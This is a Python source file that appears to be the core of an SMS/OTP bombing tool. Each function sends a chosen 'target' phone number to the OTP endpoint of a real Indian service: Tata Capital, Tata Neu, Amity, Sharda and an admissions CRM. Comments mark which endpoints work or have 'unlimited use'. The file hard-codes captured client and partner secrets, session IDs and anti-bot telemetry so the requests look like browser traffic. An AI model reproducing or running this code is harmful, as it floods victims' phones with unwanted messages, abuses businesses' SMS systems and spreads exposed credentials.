import requests

def tatacarapi(target): #unlimited use
    url = "https://hlonline.tatacapital.com/APILayer/dlp/otp/services/generateOtp"
    headers = {
            "Host": "hlonline.tatacapital.com",
            "Content-Length": "156",
            "Sec-Ch-Ua-Platform": "\"Linux\"",
            "Accept-Language": "en-US,en;q=0.9",
            "Accept": "application/json, text/plain, */*",
            "Sec-Ch-Ua": "\"Not?A_Brand\";v=\"99\", \"Chromium\";v=\"130\"",
            "Content-Type": "application/json",
            "Sec-Ch-Ua-Mobile": "?0",
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.6723.70 Safari/537.36",
            "Origin": "https://www.tatacapital.com",
            "Sec-Fetch-Site": "same-site",
            "Sec-Fetch-Mode": "cors",
            "Sec-Fetch-Dest": "empty",
            "Referer": "https://www.tatacapital.com/",
            "Accept-Encoding": "gzip, deflate, br",
            "Priority": "u=1, i",
        }

    data = {
            "mobileNumber": target,
            "isNew": 1,
            "deviceOs": "web",
            "sourceName": "Bing_Search",
            "subSourceName": None,
            "webOsCapture": "Linux x86_64",
            "deviceCapture": "Web"
        }
    try:
        response = requests.post(url, headers=headers, json=data, timeout=5)
        if response.status_code == 200:
            return "[TataCar] Otp sent successfully", -1
        else:
            return "[TataCar] Otp didn't sent", 0
    except:
        return "[TataCar] Server took long to respond..timeout", 408

def dituniversity(target):
    pass

def tataneuapi(target): #limited use
    url = "https://api.tatadigital.com/api/v3/sso/check-phone"

    headers = {
        'accept': 'application/json, text/plain, */*',
        'accept-language': 'en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7,hi;q=0.6',
        'akamai-bm-telemetry': 'a=&&&e=49A6B52F28D3D135F4405AF44BE7F6A2~YAAQJwQsFyfnqeShAQAAl4k6FwFugVpCcPd8uF1DQSjgItBG4WwkGHb4ayhURp3sbkEiV+bynY6VSM/BoNwYkBWSe9PvNIp3oKagWUBkrGqLqxN+Dj2IA0n3rV1cgxiD8vDw/dVRo+ffmbw1EbKLyuTN6xF39fasHFTM9sOZmRDyEJ1nP8NUmrN4XVu/rceoW8R0ZvtMs2A1lOV0J7K7Lz/sa3H9RLWTGj7IYYNqDeVNAKS6i5q/25OzrGy5yqlFYuu5bDBip+R1tlKg5P36+pOndMufS9UmHHfXrudO7ffuKYb1sKbCFq3nWrHQii/cWGLzBxntjzmcYD9uJVZQrzdCYBYBO7aRMy2iRAGKr5NYYggSMZk60aTRo1zN48bY39ZZUCxzGGI5Pqr98sGJZ1ItQQ==~3224375~3229251&&&sensor_data=MzsxOzI7MDszMjI0Mzc1O3o4b2Q1eE9VbzJmRzI3eFFZNHBmcy9CZkQ2WGhWcytyRjMvMGlTZU9FdzQ9OzI4LDMsMCwxLDUsMzM2OyI+Inl2OyJaNlkibCtsW3Uyekg+dzw5P2d8QCJARyJlIixtOCMiRiJBe14iVUsvImVDfSIzbSUia2RbIiw+KS86IjdWTSJQWCIub0wxJSIlInxgLT1EIjcicV1wVCUiXSJ6ZyJQInNVIiE6ImwtK2EiIC5XIlBfaCJHfihHI3hlKG9lPC16cyJNMmwiPHBmUyFyIyJ2V2YgIkAidE59LjZxOilncFRaW1AifU5+IiVJOyJPWGFRaDViIno7KmVudF0jInoiZWtudFFSIyI2SiFGW0giVCQ9ZiJWInRxWX1JeWAkZ310IkUiOyRuT1lrTyJmIiIuIlUjIiYiN3JbWCQxdyB3NkJWYUU7cVlCWHZzMng3ZEF0NVZhSElMMj0qSDpsYm0ldU1jOzU+KG0yUDp+WGFCWTQrV246QFRTeVR9clYjdFktX2Mpdls/PGBybmUgK1t0KF1HZEhSMCEkVHJsUiJjIilrI0MicCJPZjhJYyZMT15NLEZuSEtEc3lKbTBhcys8N1B1PUtiNy5qKF9OI0Z0Pi1BLWItdHBoIVV2UT9WIj0iajFRIlkiTipkYCI1In1pWDUiXUteNSg1YyIwMlEibSJZIlQiJDI7fiJvIlpBcnQ1Ij0vYiJNZGdKTCJfInd9dV8hL055IiMiMWNqQyJnIiJpd0UiTClLImBBSUEjOCIzciJQIkVLWSIwIkU1cWEiVDUvIkcgXSJNIiI2IltwbiJWeGRuPUYvIl8jQHkiSSJ2aykiJlI7VXVmVV5mbT52UTFqUUZ9MzY2KCJEOX52Ij4iIiUiRyFBIjoicm4iMkAvdl9QcnxDXldIdmprTlJObGMjPUtdYipQUVJWV1ArRSstY0REfkBjfk4kOiZmfXN1MVpoem9lLF9hTnptUD81fVc7KVpMbVsjUH1aVl1bfmJ3Mi01U1N9VFlqOFpPLyZIYWBTUDYwYGJ1SSsrInMrPSJrY3YiOW5AVU16cW1MIkoiNVJCNCJNIl1IdHZ0N0ZtIi1GYiJFLlUkICJvImk4QERLTVt8bmZvL2oibyJ2flZzOkVyIkcia3gwdiJYIkFZd3siKCJkRGp1a0tXYzE+byloIkQiQXxtInMiPkE1VFhwIDc4SHtoKUo8I0VOIi8ieEBnImd5IkBsKyJLZmMiS3F5OjtNQmtCUyI1TW41IlpKY3tKXnhBaiIqSEt+VHk0VDFfIkoiIkdWbigzUSlJPWkyZDUia1t7InJiY3hqMWk2TiIlSS0iXSJ4K1NmIngiLCJEIiVJT0gie3Z3fTpjIkZVM0UiKntUKTQvTHhPIltDLFZoImUie3ZTVFFySUEuX0B2L3A6RW9YfSJYIlRDQnoiVzpRJiAiZlFRIkwiMSIpaDYiaGB6ImU/bCJfSzciNTBjU3ciV2xJMSJvL0EuTCJkM2MrInYiIlEiKV5FIk82M3J4RG42PCJbeCIuQiYiKl06ImwiWCE9XnhILH5jYGlrSFYrcEhZSDxmJWQmPkt6cTgqQnxtMF8+QEdhLFEqVXxNaSIyWHciW2x6ImNReihMIlc6JiJMNSIpIjplUV4ieGhpVThxNjVzS14ic2gyPCJOfV0iJHx+IkA6eCFxMH4iKCshImgiIiYiZ2xSTiJEInJNRCI4Ii14STsiSiJlO2BWbVNeKiIlIkpiWTg/LjwiVC56IllibyJJIjRKIlZyLSJCeytfInkiZl1XOUc8Z25CNDRhKiJyInZtbTAzVWQibCJ+cFo4T2JDcHBWaGhydX51bFQiMyJhUmkiTCJ5N15sLitBdl8pNnlVW05bWnt+KSp+Y0RhIWNHUlYjTCIjIlt8KyJAIiJgImB7byJZdGkucSJRQFp1Z1p2InNsImBVeEoiZCJvNmZQO09FIjQiQ3ssMyJ0MFBNQlVuQlklUioicyo/KCIkIi8gKzRVIjQiRW0pcCI4Ii1bIiJOU2QiW0ciOyIrUXMiMyIwTHwxIik8SEUwZiJHZT9VOlZbSUVDVG91OyNWNj94ajVdRCNCTjldbyQzWWJMUXd3RzFlLVhHMSJmIk9AcCI7XVZwWyIxbzIicnxONkJHaDpsIjV0ayJPcjY6VDt7IiZWcDptTntMajU6SDUiaFBdIldbVTkicCIxaHAoIk0iRS9VPiJOImY2Y3J8RDJmPig8PTw6RGdZNnl1RzoqP09XYkhoICNGMU82WHhgQXYyZz1UMzokfFl8b2Z3KDA6cW49WDx2VGJ8dz9SZ0ZxWEszXSNhJGNpTSImeiJCKiJ0Imo4KGlbQSJnIkNhWSJMIk43Inc6fCJrJVBTZyJuIkB5bVlaMEZXRyhiInciVnhJP3ksLCJhIiZlOSEmaH0tUTNuT0EiWSIqeWMrIm5ePm1kTFdXc3s3PTZ5O2wiQWtQW1kkaDEsYVliQEE3eiJ2IjArPiIzIiI/YVEiekZYImgiIyJgYGYiUkRDInMifWU/Rz9dYyU/YF18fiViQ1lrSXdsaXNreCUkcGNGKTVJMHZ1cTlQdC9YaiQpN21ddClnRkY4TSJtIlNPXiJIIn06JiYzUnZ+WCtpfSRUa1RtNTh7alV0SWk9TkNPLj15aEtYaXZdRXw0ckwid0B4IiZMMCJJU2d5PEJZSV5BIk9oY1YiTHUxc0BuOF14ISJqLFoiTyIieTBVIiN3MCI3Yn0iYjROMCJAWkFYL1ooQmIiPzo7UCJGIn0iZCJtJSlFIil7NGE+W1BzYz0iKSIyUi5eImJofEEiIVcuPSJgIkc1UGBLNiNfUi1wUDdYKnw2ckQiRCJ6IlBUbEYiKnwoWCAhTCglbEA4LCJBR3pKImkicHUpRF87aCJuIlA2N1Aia0V9W3dpSkpefCJVJFZmK2JGJDNXIjpeTHRPcTJIRyJjbiI+Xll+diEgIiJxX2MiUjxlImEiZjV+VkFvOElsTjZQbEskJG1sWF5UUiNkLUIqbzlQKFg4Z2M3K1o2Qm1UTGEoaEZOMzQyQjMvcFAgOzMmRmI4Zl05MHNxMXE7SFFJcyAoW2dVaF50XWJVO2UxJiNLZlEjfVRYRjBjU25CLT1hMXpvdGd8fjgxN318PHNjbDdfWDZ5cmVbYz4gRXkjckl+cWN3YCwuUVVgRVB5UENXLFdRLXZzdmpxWjt7S1VGKlZeYGhlLDhJXXlpXTZyIyxgNih3emxzZSBiVyBtZCheOkI1SV8lP1dqdHxuVTROTzlpcVlXXnRufmBdM3YoTn5kZGQwQWhySWJ+JXtkQ2RxYzw9ODxFW19vW11Ge0BRSCgtM2J1PmksQmpye2RWcjF+T2hMa24wOF1MTzp3OmpLM0dQMTRzMm8lWl11WFV2MiFya3swO21pOCM0IHAyXVk5V2I3XjRiN1g2P15NRm4/M3UwKUdXJTheYHtpZCBLPUNab0trUX1kL2l7OTQsVjd4b303U3A6WyUqSjMxZjA4MVB2R21fLnRALERgZGUyZG1feClkJkZiK0RaWFk2ZGxyOFVBZFUwLV0zWXwpNGhFP0dfflFvTmxKUiUseWA2RUl6SCliSEAlYz5oQz5dMm14I0NiPmBGZFJeIy41e1p5cVV2aTRBeX1bN3hLW19TOkhXcz50QCVdNVomJk0lcXs9bz8/fHtZXTxAaUZgaGRCVFk2Z0UmZzF7R28wRjIhJVUqYlFIRTJDKCVUN0dxZU9uc1Z9djk6cl0uYnQqIWo/Xjlxa2FramVhVT4uQ2hQT2AwXzgmY1lAL1A1VXl3bihBNm4ocSksMSovc1B8SElGWylkPi58c1dSenQyWkxRdUM9cSBuLiNLO00welV8fHhHdGJFOnd4a1ZHMU0jdiBbIXBleWw1OFdIXlBHeFNOVC5MSHgkeCVyc1Q2bjVCTitVTFNqZHgrVVl1ZVsocmwgUyspZWpgeVZuT08oUmhyUX4qJEVHZXhORmtnbUosNEghUFNCSlJdU2VKRHtfbjVyTUpOZClVWCo7YFhtQSpLY0RxcGhwKDctRDE6IGdtOXhjdHQ0SnI5aSFEQ1s+Kz5pQjAwMDxBV2srIXxdU3soe115fVhrQVEwUSAtRDZwPmhTLjo1VHEoQkdMVkI7Y31wYXoxVn1WJGB2V1F9YWchSjshRkZxbkJWc3w4bmg8VmdOciNbI2g4bjtrKk86NmE7MCo8PnJzTmkpLVE+QWw4NzZTblEgYT9zTzBGXmxjSntmaXkvT3pTczpCbmFgLGJ0b0ZgNGdgKXpNOlJzISlkPDo2YSBJbjNfL0l0bW1BMDk8ZSwhT1Irb0U2WCwyPHxRb2k2QHtLKlEoT2R3b2k3TWEtWEQzcGVdQClaMyhOLHl+IFlmUn5oM2o7bXp5YUZeb1QhbUxIQ0J8aDd+M1EveChBZC9ySTlYUSBKS29UTHF5VCAtYnBaa09AJmN+Mix2MkR3QCtmTzMkQiQ0VVJCUm5QOEB9JHoocXhPN1Z4d3MlNnRMOStzVjt1QmspKnc7ZlQmMiQwM0s/P25pKFJSSncvdEBEeiFhWTt2M05YRiVINyoqLTQ4TURHNy9TLCMrR3dfRTlzIGZkPSVLfS4tXiB0YnJuMTBGTF5HQWlDSV8lUTAhfG5rYm5GNmJAMEl0Tlo5VEV0fkFAW0ZJI1pscUt3ZVZbUUtGTkE0XkNJWT5pbWYlJFlmJSlORE8lZyMkVjcsfnohMTVCKipNO0pjSiMufUZYJTZedTs4QnheeTNwTEk7VE1ibXVkYEAwSmZDMioyU3Y/Xy1GaCEtb1FsLHhbY09nZSAxSDxCI2UxUEB7ODtwMGUmUmk0RGFOO151Z1NYTm55Pl12b2ZdSW83Mm4tNnMwbCRuKVohNXlwO11PRVFXeCNRZCx4NH15SWpoTH58XypsQHk5czFGQjRuMTcqQj1ie0hdL0BWQDZkOkEvSXJTfmw7cEYmPWJYZkFqYFBsIVVjOl0xTF1NTyNSVmIrSi9QQiNzQ3g7bnt+USsoekRTMlAwS34vUlNUNG53fV8gXiQqVVAvcj9lY31kPFA5ayFuM3AzXyFCRVA6ICAoajB7U1I7LW5hLF5gfmBKUVssTX5KPVs9VzQ+UDV2KzB3ODd3I2hgNjdjRFthXz9NYz5eNXRRI2w2ZXshdWx7NXZTSDM3KClnXTZ2OFs+MkxiMF5IIGlBOGU5U2FZS2sxbVFELUI1QykoakRnOS5uKVIsV04kKVdKfFN0RH4uRmxnO0MlPy1EO0Ymai9dVFF3JXhQOSssZ08oZzldW1YmQDkgLiEvOEhKWDUjQHJ0e01uVjEpZ2xfVTR+SXR6IE5ua0xoYyYkRC5DNDhkLTo6bjooYWNXVURHOHlNeCMuVSogfDMxW24lJkAqKWE/QUojTU82Oys0Kzh5b0BtfC9rSlBGX2IuNFNpfXJ5Xi9HUTVlbEdUTFtjX1dRLGUhMGhOWWFuKFFpPkJeXlpLIUBVM3B1W3Z1MS87KTFtTmB7aEtbWSAtZHxEXzg0QSVtLEs2am9ofiVQQGFPTzp4RGFLQU1MKDltL2ItS2BwTkVxJXpdYWAkLUtMe2soaUshQy8kO0pzKXU0bTRdcDsgdT5kVEhdT3R9R2V8Kz8hfTRjaF5yM1AwaCt0O30sRjA0ZjEqdS01VHc8WyowQjYyYCMuMEVTLmxWIlgiPGd7IlYiLiB+SEgiTSIodiREIkBzQSIvZjNsIjU3NFk9WX59NHRIaWZJJiJXTlM9QyI0OXBGIjNqJCJzUDMiPChNIlNYMWQiT3w8bCJAWTJUIGh5SiI1NiJtfCIkPiI0JEh2IiZnQ1QidWciVlctZCJgIm9WRCJLZFsieTZ+IyJgKFIiblAifUU3Ii1uRHxWIiMvRXVgfkpwN0FwI195cFAvaEM7KXwzUCJpIm1ZNCJzIlt3IlYieHZVVyJSWkYqKmdUNSR5InMxdzEiMCJwWUI/MyhQbm13IzYgLTUsRTIiayJVLi4ibyhldGp+bE45aWI1IjwiZyJqcHBtIisiKDohbiJkIkozWTkicyJURj5yXyVVVlIqVks6Ii5OSCJKY0RPbyJ6Ij9sIixBeCJbYS89IlQiZC9uZV1wbC4iRVpYIj9fTyIsIjN8ZmgiWUtSIntMcyJlNWZOU1EuWGE0N1NFSCZVenpmLihme14iTF1UIlUiQSJ+a1gidyZIIlQiT15POitRPzVbZWB8a25yMyI5IjZOdyJmImg2RHszYCI5IjQrejMiQHAqczIjSEQiK0ghIlBzZ0lZZi1JfDpuL1pjZFQ2ImdQQiJzIjpvbywtcllkS35pWDEyK2ZLZFB7eWNzNi1ESGNxdCw9TnA1YHIoXmQrVk1gYipMakc0Om03SGwxOlJ1Y0FSUEgpIDJITFMjRkBoYXwuWn5GJSI/IjZkPCEiZSIxekBPeTQiciJAeHNxIiUiIjArPSJEeFsiQyIieCJBOzo2Im4iVSJGKyQiMDZjIiQjSSI9d1ciWil3LEl0IFQqezhdLjsiX35dbz89TU88TiJbIjo9PHl2VztkNE5RRSY5XSIkInVsQXoiayIoaE86b04lOVVHZGRzMWdII3QgbVUmWCZlXntZO1soQE9wLT9OZmNsfHdDa1d5eTYjdGJ+WD0+bDIweiNqNEAkIk1JVSJIIzQiQSI5MikiL1hvIj50d1srInwiOCMiSyJld3c3IksiVWNoX3QoJWY4UXM6IlNqUykiUlkia2tQZiI1Ik13ayJPIkpidXoiYUhmQjMiTV1OIlkiNiMiVSJFNTkzIjEiayJiLSoiND4gInlKRVBuPSUiPD5NImEiSDBfKDYiNyJqOTZZIjEiMSJ7Ino4SXgiT2oiZ2FkImoiMV9sdlU6PihCRG5zPEVjVWE6cyRFeT89LDcvPztANSleP0daPHshID1gICZbazEpLGdRYnldMDMpMjNQTmBhVypxfUUob3NqNEtyNFp8O0hXQCNMUzx1dXkyN05RW11mPyhQXU89SVgmO3M3aCVMVXNHQGV5ZklVW24lQUdzbmNZOWgvKmYjI1dzYHdhekpSeWNoJUE5eyw3XWEoO1lYbFVGb0Y+K09oMk8xVz9rRFBoWWAsUkc7TlYoNGAqSURZTkkhUVQ+V3xPdWEze1AkPFptVylkW0hmelJlNlEhKUw/QHFIR0RyPWZCfmNGJWIpUEpDLGFeUX0lWCBedFFoK3UgVUNGTG4rKU46cmxIKlIsJDpwTFZYej5tQX42fCZKVFYydzE+Yz4hYEM3I2VQd01YdUs1Oz9zLWw7eFItSXAhIG9ddXVJKHNMSDs1eG04dyw2LmN5LF95aDN6VDVVIz5HNCk3VD1jX0FLNDl8dU8kQl9FL0xhQV1NJHpJNloyP2BZTWV0ZDowfi52I3NvSTxMI2dWcjx0ODdlYCkqSzJMb2BSekMgYGpbY29qaGVIL1VxeGoqRjZrWztDeW1DLkFzYGgrSTYuICs3OkVLUDstT3wga0VkSiUgYVlISiNoLmBTWy5bTEhFQ1BleiElbG45Y2x0RGlXMTd+MHcoYERwP0RTLE9XQlVgcnU6P1hIQ31MaWtCZlY6TzdEQTJ4cDt+ejRnTEU4V24jN09eenJvSyw2PX1KSTtAPFFEWUVBc1BadUM5LDdOS300XXIkJDNyWm4hbj0+IzMxTURnVk8qbSA6dWpmbjhGezZoeDY2QDJzPk8vaXpiKntBR2NXWkAyRlZBMT5OaTdZdU92Lz5URjJKdlo6T0FYYCgoUlRZOSNFbmNHW3NAY0NkOWw3QVE7O2x8e1lhaTI8YG46Mks6IVcmcmwjLmI3cjZyMWcqRjcsZCR8dSE1WGU4PnJsPyQlUGptczFIe08zaEZxTHEqMSNeKjR6NkVuK2B0QFBoWlg5bWttLFMvW0AwdEYoOmZoYjx0fWk8RyNAejttajYyQXBSW1YhSyhqVSx7XUJeN0VBLVdrWS1DfT94OXA0UWRpRSgzPWpAJmZgNS5pVSRgbG1ONT9CcjNxNHlMLU16fS1iT1tyVnh6VUcrLmJiLHBxNXpbeTFWclEgbT8qTSoxPnx4I0FyTD4sOnomcms3bDQ9OSg8UjRBL3FNK3VFdS9RNSxQa0VyemVqX2VWVy52M1JNM1RlSHFmSUVxajFrJkU+OFl4YDc6LUU0Syw5dmwsX05FYiNYMzJqaE02aFNpMSk0UnlvVWBZa2B0aG5iVH1PQz1bMGZLPC0sbGZNNGUqLXZMcW5WcW0lID03QjV8UH0sLGIkelBRNUAhKXNeNlJgVzpmZkhgXSQ5T0xrY2J6aGl4SnR1SEY7VDRBLShCIy5FfGIiOSI8amUiciJxIlIifFErViJAIm4xdjNAPm1PX1BCdiJteTwiOzhAaG5jYCJAfWMuIikiOD9GR0Q2cll2ImhQSiJldUoiXygtKDp1XSE1d18uSCJQYVsiQiIiVnczIkxrXyJ6Q2QiNUhYIiBuIy40JCJncXBZaH1zLXxvfDw2JkdCZ3ZCYWssam97e20tSUEyNCJbInFBaWgiZiIiQyJvLUUiVzlMOloiJVpoIiwiKzZOVyEvZ3Q/RUlALyJwY2c6Ik9FKmg1akFwICokelNCJUFBIipOaj0iKHFzI2BbWVIiR21kMHlHOlJufHtaLCJ4Ij5+S30idyJHIkIiQFVqNSI4Inh2bDx6RipSJVJUUWVIJVlzYUEiLSI8W0EwIjwiTl4+KXBiN1J4R1JURVptJDtpSXJlUkYsY2x3XVJMMnxLWkU9aF9jVHlDdVpFMzUsajhgUEIocC5qZyNsQmhDfWRSNndUOykhTEQlXUU7YSFLO0gqe0ImIF1zJXViej18WDxacGxuaFphUGA0c3IxInMidWtmSiJrO1ZZRDAuIjIiZCJOYnVqIlAiInIiTS5POCJUIkMydVUpflRqLGVzZm9vJVpoZ2coNVooIW5tdGFuLj53IVdtSDloeTk0Yys8ei54L3xbIzZ5ZUI6RkFkfWdBJVElPi1fTFpfOHI7XyhfJG04N2BHTjVjPSp7LWBqY242KH17QHtAJWJjdmlsSi4heTQpcT9OUE96V3M4cEsqNT4uRUhMQjVPKWAyIFJMWDJQbyk4OFlIfjA2Q0YlRn48fGx5PEBCKmFBIltKJCIsP2MiaHYiSmh4ViJlInVub2YlIlNqaSJhO3YiJSJ8ZT9hUUtGOSJJIlBQQmMibVJRIlhFfiJeImdFN1hqZVFmckdXOGRDIioiKix6IigiJm1gXkEpPFV8fiskQ21SaS5BUnVeJWJtSyFqVFF1WSszM1Jqe1dXO35APjB6Ij0iQHZSfSJCe0gqJlFAIlp8NCJrIjRLfDtocSpPelExIiYiUEF2WiIpIjhIdyJ4ImpZbjAiMkV+N3AuMkArIjAyNCJRImZSMSgiQSJ2MUklImkiX35nRjYiWCNBIjxuWiI7Y3ljNSJfSTEiaCJLTTN0JS9adUIjVSxhLE5SYUEvREc1WDt3fmpaQUIiOCIyJV0iUnlGIk8iTkp2QSJvRC91Q0VnTEk3IiBOIlkiQiI+IiVHaCJOInQxIUIlNFJBPCJXQG4iVEJOIlsiLCIvIi0zSW0iciI6IGldIlJuIyJgKT8iLiJXZXxNPyJZIk40Ni0i&&&j=AAQAAAAG%2f%2f%2f%2f%2f802z3C9CSpuuoanLQD0ynKhb5XgpP7OEQriEUSOeDlnIy6U2JLIpAkcydVAmQkvo3g+FoD8+PH01cs+aSCdxjAd%2fwl6bsqFwz0H',
        'anonymous_id': '01210633-27a4-4626-8b09-4df96d032593',
        'cache-control': 'no-cache',
        'client_id': 'TCP-WEB-APP',
        'client_secret': '6fe27bd7-658d-4d28-ab66-a71da9637529',
        'content-type': 'application/json',
        'neu-app-version': '6.1.0',
        'origin': 'https://www.tataneu.com',
        'pragma': 'no-cache',
        'priority': 'u=1, i',
        'referer': 'https://www.tataneu.com/',
        'referring-client': 'https://www.tataneu.com',
        'request_id': 'd436c4bf-99d5-44b7-8006-03b4dd5397e9',
        'sec-ch-ua': '"Chromium";v="158", "Not.A/Brand";v="24", "Google Chrome";v="158"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'cross-site',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36',
        'x-request-id': 'd436c4bf-99d5-44b7-8006-03b4dd5397e9',
    }

    json_data = {
        'countryCode': '91',
        'phone': target,
        'referralCode': '',
        'sendOtp': True,
    }
    try:
        response = requests.post(url=url, headers=headers, json=json_data, timeout=5)
        if response.status_code == 200:
            return "[TataNeu] Otp sent successfully", -1
        else:
            return "[TataNeu] Otp didn't sent", 0
    except:
        return "[TataNeu] Server took long to respond..timeout", 408

def amityapi(target): #working
    url = "https://portal.amity.edu/onlineform/api/v1/Campaign/send-otp"

    headers = {
        'accept': 'application/json, text/plain, */*',
        'accept-language': 'en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7,hi;q=0.6',
        'cache-control': 'no-cache',
        'content-type': 'application/json',
        'origin': 'https://noida.amity.edu',
        'partner-id': 'website',
        'partner-secret': 'hz3Dm2xIKWqFnQ0Ht9qISZXYi0FIXxscMeinDOaP',
        'pragma': 'no-cache',
        'priority': 'u=1, i',
        'referer': 'https://noida.amity.edu/',
        'sec-ch-ua': '"Chromium";v="158", "Not.A/Brand";v="24", "Google Chrome";v="158"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-site',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36',
    }

    json_data = {
        'firstName': 'RED MAN',
        'email': 'redman@gmail.com',
        'countryCode': '+91',
        'mobile': target,
        'pageUrl': 'https://noida.amity.edu/admission-open/btech/',
        'courseCode': '',
        'sessionId': 'mwyqf3vl7kphxd821pe1q29uugccs8',
        'utmSource': 'Perf',
        'utmMedium': 'Google_Search',
        'utmCampaign': 'Perf-Google-Search-Brand-UG-Btech-Noida-NCR-26102026',
        'utmContent': 'Amity-Btech-Phrase',
        'utmTerm': 'amity btech',
        'utmLocation': '9151160',
        'sourceReferral': '',
        'sGCLID': 'Cj0KCQiA8aTYBhCvARIsAJFINlfenYwjCTa6IeSScAf_PIUCjVPLt8jheY0pokdfIJZIAYk18O9sujYaAjICEALw_wcB',
        'state': '',
        'city': '',
        'campusId': '1',
    }

    try:
        response = requests.post(url=url, headers=headers, json=json_data, timeout=5)
        if response.status_code == 200:
            return "[Amity] Otp sent successfully", -1
        else:
            return "[Amity] Otp didn't sent", 0
    except:
        return "[Amity] Server took long to respond..timeout", 408

def shardaapi(target):
    url = "https://lmsapi.sharda.ac.in/public/get-register-otp"
    headers = {
        'accept': '*/*',
        'accept-language': 'en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7,hi;q=0.6',
        'cache-control': 'no-cache',
        'content-type': 'application/json',
        'origin': 'https://www.sharda.ac.in',
        'pragma': 'no-cache',
        'priority': 'u=1, i',
        'referer': 'https://www.sharda.ac.in/',
        'sec-ch-ua': '"Chromium";v="158", "Not.A/Brand";v="24", "Google Chrome";v="158"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-site',
        'sessionid': 'iAD0axpuU4v999kgo72i',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36',
    }

    json_data = {
        'name': 'Me kali',
        'email': 'mekali@gmail.com',
        'country_id': '101',
        'mobile_isd_code': '+91',
        'mobile': target,
        'gender_id': '',
        'state_id': '54',
        'city_id': '7735',
        'city': 'Achanta',
        'ac_id': '',
        'institute_id': '',
        'discipline_id': '14',
        'sub_discipline_id': '',
        'lead_course_id': '',
        'lead_specialization_id': '1344',
        'neet_rollno': '',
        'neet_marks': '',
        'neet_rank': '',
        'reference_by': '',
        'captcha': '',
        'lpage': 'https://www.sharda.ac.in/apply',
        'cuid': '',
        'utm_source': 'SU_Website',
        'utm_medium': 'Course_Page',
        'utm_campaign': 'SU_Admissions_2026',
        'gclid': '',
        'gbraid': '',
        'wbraid': '',
        'google_campaign_id': '',
        'google_ad_group_id': '',
        'google_ad_id': '',
        'utm_term': '',
        'utm_content': '',
        'utm_keyword': '',
        'referrer': '',
        'fbp': 'fb.2.1795770300561.280753139519256800',
        'fbc': '',
        'fbclid': '',
        'meta_campaign_id': '',
        'meta_adset_id': '',
        'meta_ad_id': '',
        'widget_id': 65,
        'iagree_checked': 'Y',
    }

    try:
        response = requests.post(url=url, headers=headers, json=json_data, timeout=5)
        if response.status_code == 200:
            return "[Sharda] Otp sent successfully", -1
        else:
            return "[Sharda] Otp didn't sent", 0
    except:
        return "[Sharda] Server took long to respond..timeout", 408

def anantapi(target):
    url = "https://api.edmissioncrm.com/sms-templates/8c5b047f-54f7-4653-862b-aef34bc4f712/otp"
    headers = {
    'accept': 'application/json, text/plain, */*',
    'accept-language': 'en-IN,en-GB;q=0.9,en-US;q=0.8,en;q=0.7,hi;q=0.6',
    'cache-control': 'no-cache',
    'content-type': 'application/json',
    'organization-id': '52ad2789-cc92-44d0-9f49-47fa281fe01d',
    'origin': 'https://form.edmissioncrm.com',
    'pragma': 'no-cache',
    'priority': 'u=1, i',
    'referer': 'https://form.edmissioncrm.com/',
    'sec-ch-ua': '"Chromium";v="158", "Not.A/Brand";v="24", "Google Chrome";v="158"',
    'sec-ch-ua-mobile': '?0',
    'sec-ch-ua-platform': '"Windows"',
    'sec-fetch-dest': 'empty',
    'sec-fetch-mode': 'cors',
    'sec-fetch-site': 'same-site',
    'sec-fetch-storage-access': 'active',
    'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36',
    }

    json_data = {
    'phone_number': target,
    'organization_id': '52ad2789-cc92-44d0-9f49-47fa281fe01d',
    'variables': {
        'phone_number': target,
        'country_code': '+91',
    },
    }

    try:
        response = requests.post(url=url, headers=headers, json=json_data, timeout=5)
        if response.status_code == 200:
            return "[Anant] Otp sent successfully", -1
        else:
            return "[Anant] Otp didn't sent", 0
    except:
        return "[Anant] Server took long to respond..timeout", 408

